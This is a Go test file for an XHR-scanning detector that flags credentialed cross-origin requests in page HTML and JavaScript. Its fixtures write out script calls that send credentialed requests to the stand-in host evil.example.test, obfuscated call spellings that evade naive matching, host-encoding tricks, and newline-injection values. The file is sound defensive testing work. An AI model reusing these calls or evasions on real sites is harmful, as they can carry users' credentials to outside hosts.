package xhrguard

import (
	"reflect"
	"strings"
	"testing"

	"github.com/juraijmughal378-png/b0la-hunt3r/go/internal/models"
)

const wave62LoudCall = `x.open("GET","https://evil.example.test/"); x.withCredentials = true;`

// Same call with single quotes, for embedding in a
// double-quoted handler attribute.
const wave62LoudCallSQ = `x.open('GET','https://evil.example.test/'); x.withCredentials = true;`

// Wave 62: code a browser never executes must stay quiet —
// raw-text/RCDATA/template/noscript content, bogus comments,
// closing-tag attributes, lookalike on* attributes, non-JS
// script types, regex literals after keywords, HTML-like
// comments and forged placeholder bytes. The inert element's
// own real handler still counts.
func TestWave62InertContextsQuiet(t *testing.T) {
	bodies := []string{
		`<textarea><script>` + wave62LoudCall + `</script></textarea>`,
		`<title><script>` + wave62LoudCall + `</script></title>`,
		`<style><script>` + wave62LoudCall + `</script></style>`,
		`<template><script>` + wave62LoudCall + `</script></template>`,
		`<template><template><script>` + wave62LoudCall + `</script></template></template>`,
		`<noscript><script>` + wave62LoudCall + `</script></noscript>`,
		`<noscript><img src=x onerror="` + wave62LoudCallSQ + `"></noscript>`,
		`<xmp><script>` + wave62LoudCall + `</script></xmp>`,
		`<iframe><script>` + wave62LoudCall + `</script></iframe>`,
		`<plaintext><script>` + wave62LoudCall + `</script>`,
		`<?php <script>` + wave62LoudCall + `</script> ?>`,
		`<![CDATA[<script>` + wave62LoudCall + `</script>]]>`,
		`<div></div onclick="` + wave62LoudCallSQ + `">`,
		`</script onclick="` + wave62LoudCallSQ + `">`,
		`<div once="` + wave62LoudCallSQ + `"></div>`,
		`<div online="` + wave62LoudCallSQ + `"></div>`,
		`<div on-click="` + wave62LoudCallSQ + `"></div>`,
		`<div onbanana="` + wave62LoudCallSQ + `"></div>`,
		`<div data-onclick="` + wave62LoudCallSQ + `"></div>`,
		`<script type="importmap">{"x":"` + wave62LoudCall + `"}</script>`,
		`<script type="application/json">` + wave62LoudCall + `</script>`,
		`<script type="text/html">` + wave62LoudCall + `</script>`,
		`<script>function f(){ return /x.open("GET","https:\/\/evil.example.test\/")/.test(s); }</script>`,
		"<script><!-- " + wave62LoudCall + "\n</script>",
		"<script>var s = `x.open('GET','https://evil.example.test/')`;</script>",
		// Forged lexer placeholders: raw \x01N\x02 bytes in
		// source are not string literals a browser ran.
		"<script>var a=\"GET\"; var b=\"https://evil.example.test/\";" +
			" x.open(\x010\x02,\x011\x02); x.withCredentials = true;</script>",
	}
	for _, body := range bodies {
		if entries := hardAnalyze("https://app.example.test/x", body); len(entries) != 0 {
			t.Fatalf("%q: entries = %+v, want none", body, entries)
		}
	}
	// A real handler on the inert element itself, and a
	// script element's own onload, do execute.
	for _, body := range []string{
		`<textarea onclick="` + wave62LoudCallSQ + `">text</textarea>`,
		`<script onload="` + wave62LoudCallSQ + `"></script>`,
		`<div onclick="` + wave62LoudCallSQ + `"></div>`,
	} {
		entries := hardAnalyze("https://app.example.test/x", body)
		if len(entries) != 1 || entries[0].Verdict != VerdictCredentialedCrossOrigin ||
			!entries[0].Loud || entries[0].Hits != 1 {
			t.Fatalf("%q: entries = %+v, want 1 loud credentialed", body, entries)
		}
	}
}

// Wave 62: executed spellings count — bracket concatenation,
// optional bracket access, hex-escaped member names (which
// carry no "op" for the prefilter), qualified receivers,
// simple receiver aliases, parenthesised receivers/literals,
// call-result receivers and open.call. A different qualified
// receiver's flag does not taint, and popup open() shapes
// stay out.
func TestWave62ExecutedSpellingsCount(t *testing.T) {
	loud := []string{
		`<script>x["op"+"en"]("GET","https://evil.example.test/"); x["with"+"Credentials"] = true;</script>`,
		`<script>x["o"+"p"+"e"+"n"]("GET","https://evil.example.test/"); x.withCredentials = true;</script>`,
		`<script>x?.["open"]?.("GET","https://evil.example.test/"); x.withCredentials = true;</script>`,
		`<script>x["\x6fpen"]("GET","https://evil.example.test/"); x.withCredentials = true;</script>`,
		`<script>obj.xhr.open("GET","https://evil.example.test/"); obj.xhr.withCredentials = true;</script>`,
		`<script>window.xhr.open("GET","https://evil.example.test/"); window.xhr.withCredentials = true;</script>`,
		`<script>const y = x; y.open("GET","https://evil.example.test/"); x.withCredentials = true;</script>`,
		`<script>const y = obj.xhr; y.open("GET","https://evil.example.test/"); obj.xhr.withCredentials = true;</script>`,
		`<script>(x).open("GET","https://evil.example.test/"); x.withCredentials = true;</script>`,
		`<script>x.open(("GET"),("https://evil.example.test/")); x.withCredentials = true;</script>`,
		`<script>x.open.call(x,"GET","https://evil.example.test/"); x.withCredentials = true;</script>`,
		`<script>x.open.apply(x,["GET","https://evil.example.test/"]); x.withCredentials = true;</script>`,
		"<script>x[`op${'en'}`]('GET','https://evil.example.test/'); x.withCredentials = true;</script>",
		"<script>x.open(`GE${'T'}`,`https://evil.example.test${'/'}`); x.withCredentials = true;</script>",
		`<script>x[("open")]("GET","https://evil.example.test/"); x.withCredentials = true;</script>`,
		`<script>x.open("GET","https://evil.example.test/"); x.withCredentials = !!true;</script>`,
		`<script>x.open("GET","https://evil.example.test/"); x.withCredentials = (true);</script>`,
		`<script>x.open("GET","https://evil.example.test/"); x.withCredentials = 0x1;</script>`,
	}
	for _, body := range loud {
		entries := hardAnalyze("https://app.example.test/x", body)
		if len(entries) != 1 || entries[0].Verdict != VerdictCredentialedCrossOrigin ||
			!entries[0].Loud || entries[0].Hits != 1 {
			t.Fatalf("%q: entries = %+v, want 1 loud credentialed", body, entries)
		}
	}
	// Quiet cross-origin: another object's flag, a reassigned
	// alias, and anonymous call-result receivers (inventoried,
	// never credentialed by a name).
	quiet := []string{
		`<script>a.xhr.open("GET","https://evil.example.test/"); b.xhr.withCredentials = true;</script>`,
		`<script>let y = x; y = z; y.open("GET","https://evil.example.test/"); x.withCredentials = true;</script>`,
		`<script>new XMLHttpRequest().open("GET","https://evil.example.test/"); x.withCredentials = true;</script>`,
		`<script>getXHR().open("GET","https://evil.example.test/");</script>`,
		`<script>arr[0].open("GET","https://evil.example.test/");</script>`,
	}
	for _, body := range quiet {
		entries := hardAnalyze("https://app.example.test/x", body)
		if len(entries) != 1 || entries[0].Verdict != VerdictCrossOrigin || entries[0].Loud {
			t.Fatalf("%q: entries = %+v, want quiet cross-origin", body, entries)
		}
	}
	// Popup/document open() is not XHR, however qualified.
	for _, body := range []string{
		`<script>window.document.open("GET","https://evil.example.test/")</script>`,
		`<script>frame.contentWindow.open("GET","https://evil.example.test/")</script>`,
		`<script>const w = window; w.open("GET","https://evil.example.test/")</script>`,
		`<script>parent.open("GET","https://evil.example.test/")</script>`,
	} {
		if entries := hardAnalyze("https://app.example.test/x", body); len(entries) != 0 {
			t.Fatalf("%q: entries = %+v, want none", body, entries)
		}
	}
	// A downgrade through a call-result receiver is still loud.
	entries := hardAnalyze("https://app.example.test/x",
		`<script>new XMLHttpRequest().open("GET","http://app.example.test/api")</script>`)
	if len(entries) != 1 || entries[0].Verdict != VerdictHTTPDowngrade || !entries[0].Loud {
		t.Fatalf("entries = %+v, want loud downgrade", entries)
	}
}

// Wave 62: loopback and host spellings a browser folds to
// the page origin are not loud, percent-encoded hosts decode
// before comparison, and an http loopback target from an
// https page is not a cleartext downgrade (potentially
// trustworthy), though credentialed cross-host loopback
// still is loud.
func TestWave62LoopbackAndHostSpellingsNotLoud(t *testing.T) {
	same := []struct{ pageURL, target string }{
		{"https://127.0.0.1/x", "https://2130706433/api"},
		{"https://127.0.0.1/x", "https://0177.0.0.1/api"},
		{"https://127.0.0.1/x", "https://0x7f.1/api"},
		{"https://127.0.0.1/x", "https://127.0.0.1./api"},
		{"https://127.0.0.1/x", "https://%31%32%37.0.0.1/api"},
		{"https://[::1]/x", "https://[0:0:0:0:0:0:0:1]/api"},
		{"https://localhost/x", "https://localhost./api"},
		{"https://app.example.test/x", "https://%61pp.example.test/api"},
		{"https://app.example.test/x", "https://app%2eexample%2etest/api"},
		{"https://app.example.test/x", "https://app\u3002example\u3002test/api"},
		{"https://127.0.0.1/x", "http://127.1/api"},
		{"https://localhost/x", "http://localhost./api"},
	}
	for _, tc := range same {
		entries := hardAnalyze(tc.pageURL,
			`<script>x.open("GET","`+tc.target+`"); x.withCredentials = true;</script>`)
		if len(entries) != 1 || entries[0].Verdict != VerdictSameOrigin || entries[0].Loud {
			t.Fatalf("page %q target %q: entries = %+v, want quiet same-origin",
				tc.pageURL, tc.target, entries)
		}
	}
	// http loopback from another https host: no downgrade
	// verdict, but credentials to another host stay loud;
	// without credentials it is quiet cross-origin.
	entries := hardAnalyze("https://app.example.test/x",
		`<script>x.open("GET","http://127.0.0.1/api"); x.withCredentials = true;</script>`)
	if len(entries) != 1 || entries[0].Verdict != VerdictCredentialedCrossOrigin {
		t.Fatalf("entries = %+v, want only loud credentialed", entries)
	}
	entries = hardAnalyze("https://app.example.test/x",
		`<script>x.open("GET","http://[::1]/api")</script>`)
	if len(entries) != 1 || entries[0].Verdict != VerdictCrossOrigin || entries[0].Loud {
		t.Fatalf("entries = %+v, want quiet cross-origin", entries)
	}
	// Spellings a browser resolves to the other host, and
	// a percent-encoded cross host, are loud. (Same-scheme
	// https:host without a double slash is a relative path
	// on the page origin — see review_20261228_test.go.)
	for _, target := range []string{
		"///evil.example.test/api",
		"https://%65vil.example.test/api",
	} {
		entries := hardAnalyze("https://app.example.test/x",
			`<script>x.open("GET","`+target+`"); x.withCredentials = true;</script>`)
		if len(entries) != 1 || entries[0].Verdict != VerdictCredentialedCrossOrigin {
			t.Fatalf("target %q: entries = %+v, want loud credentialed", target, entries)
		}
	}
	// An IPv4-mapped IPv6 host is a different origin from
	// the dotted IPv4 host: folding must not over-merge.
	entries = hardAnalyze("https://127.0.0.1/x",
		`<script>x.open("GET","https://[::ffff:127.0.0.1]/api"); x.withCredentials = true;</script>`)
	if len(entries) != 1 || entries[0].Verdict != VerdictCredentialedCrossOrigin {
		t.Fatalf("entries = %+v, want loud credentialed", entries)
	}
}

// Wave 62: aggregation padding and injection — padded and
// empty identities, padded/injected methods, secret-bearing
// page paths and targets, and reversed-input determinism.
func TestWave62AggregationIdentityMethodSecretsDeterminism(t *testing.T) {
	exchanges := []models.Exchange{
		covExchange("", " get ", 200, "https://app.example.test/x", covLoudBody),
		covExchange("   ", "GET", 200, "https://app.example.test/x", covLoudBody),
		covExchange(" alice ", "GET", 201, "https://app.example.test/x", covLoudBody),
		covExchange("alice", "get", 200, "https://app.example.test/x", covLoudBody),
	}
	entries := Analyze(exchanges)
	if len(entries) != 1 || entries[0].Hits != 4 || entries[0].Method != "GET" ||
		!reflect.DeepEqual(entries[0].Identities, []string{"alice"}) {
		t.Fatalf("entries = %+v, want 4 hits, GET, [alice]", entries)
	}
	reversed := []models.Exchange{exchanges[3], exchanges[2], exchanges[1], exchanges[0]}
	if got := Analyze(reversed); !reflect.DeepEqual(got, entries) {
		t.Fatalf("reversed = %+v, want %+v", got, entries)
	}

	// Newlines/commas in identity or method must not inject
	// a second Detail line or a fake identity.
	entries = Analyze([]models.Exchange{
		covExchange("alice\nFAKE-LOUD, bob", "GET\r\nFAKE", 200,
			"https://app.example.test/x", covLoudBody),
	})
	if len(entries) != 1 {
		t.Fatalf("entries = %+v", entries)
	}
	if d := entries[0].Detail(); strings.ContainsAny(d, "\n\r") ||
		len(entries[0].Identities) != 1 ||
		strings.ContainsAny(entries[0].Identities[0], "\n\r,") ||
		strings.ContainsAny(entries[0].Method, " \n\r") {
		t.Fatalf("injection survived: entry = %+v detail = %q", entries[0], d)
	}

	// Secrets in the target (userinfo, query) and a token or
	// newline in the page path never reach the output.
	entries = Analyze([]models.Exchange{
		page("https://app.example.test/reset/Ab3dEf6hIjKlMnOpQrStUvWxYz0123456789",
			`<script>x.open("GET","https://user:SECRET-PASS@evil.example.test/me?token=SECRET-TOK"); x.withCredentials = true;</script>`),
		page("https://app.example.test/a%0AFAKE-LOUD/x", covLoudBody),
	})
	for _, e := range entries {
		blob := e.Template + "|" + e.Method + "|" + strings.Join(e.Shapes, ",") +
			"|" + strings.Join(e.Identities, ",") + "|" + e.Detail()
		for _, secret := range []string{"SECRET-PASS", "SECRET-TOK", "evil.example",
			"Ab3dEf6hIjKlMnOpQrStUvWxYz0123456789", "\n", "\r"} {
			if strings.Contains(blob, secret) {
				t.Fatalf("output leaks %q: %q", secret, blob)
			}
		}
	}
	if len(entries) != 2 {
		t.Fatalf("entries = %+v, want 2 templates", entries)
	}
}

// Wave 62: malformed and huge inputs terminate promptly —
// a stray '>' in attribute text (parseAttrs progress), deeply
// nested template literals (no exponential rescan), many
// comments and many nested templates — and a real call after
// the noise still counts.
func TestWave62MalformedAndHugeNoHang(t *testing.T) {
	// Unquoted attribute value swallowing a quoted '>':
	// tokenising must make progress past the stray '>'.
	entries := hardAnalyze("https://app.example.test/x",
		`<div a=b"c>d" onclick="`+wave62LoudCallSQ+`"></div>`)
	if len(entries) != 1 || entries[0].Verdict != VerdictCredentialedCrossOrigin {
		t.Fatalf("stray-> entries = %+v, want 1 loud credentialed", entries)
	}
	if got := parseAttrs(`> = > onclick="x"`); got["onclick"] != "x" {
		t.Fatalf("parseAttrs stray = %v", got)
	}

	// 200-deep nested template interpolation, then a real
	// call: bounded work, the real call counts once.
	deep := "<script>var s = " + strings.Repeat("`${", 200) + "1" +
		strings.Repeat("}`", 200) + `; y.open("GET","/api");</script>`
	entries = hardAnalyze("https://app.example.test/x", deep)
	if len(entries) != 1 || entries[0].Verdict != VerdictSameOrigin || entries[0].Hits != 1 {
		t.Fatalf("deep template entries = %+v, want 1 same-origin hit", entries)
	}

	// Many comments (HTML and JS) and many nested inert
	// templates around one real call.
	body := strings.Repeat("<!-- x.open(\"GET\",\"https://evil.example.test/\") -->", 2000) +
		strings.Repeat("<template>", 2000) +
		`<script>` + wave62LoudCall + `</script>` +
		strings.Repeat("</template>", 2000) +
		"<script>" + strings.Repeat("/* x.open('GET','https://evil.example.test/') */", 2000) +
		`y.open("GET","/api");</script>`
	entries = hardAnalyze("https://app.example.test/x", body)
	if len(entries) != 1 || entries[0].Verdict != VerdictSameOrigin || entries[0].Hits != 1 {
		t.Fatalf("many-comments entries = %+v, want 1 same-origin hit", entries)
	}

	// A long dotted chain and many incomplete calls scan
	// in bounded time and stay quiet.
	body = "<script>" + strings.Repeat("a.", 60000) + "b;" +
		strings.Repeat(`x.open("GET",`, 10000) + "</script>"
	if entries := hardAnalyze("https://app.example.test/x", body); len(entries) != 0 {
		t.Fatalf("dotted-chain entries = %+v, want none", entries)
	}

	// Empty and truncated shapes stay quiet.
	for _, body := range []string{"", "<", "<script", "<div a='", "<script>x.open(",
		"<script>x.open(\"GET\"", "<textarea", "</", "<!", "<?"} {
		if entries := hardAnalyze("https://app.example.test/x", body); len(entries) != 0 {
			t.Fatalf("%q: entries = %+v, want none", body, entries)
		}
	}
}
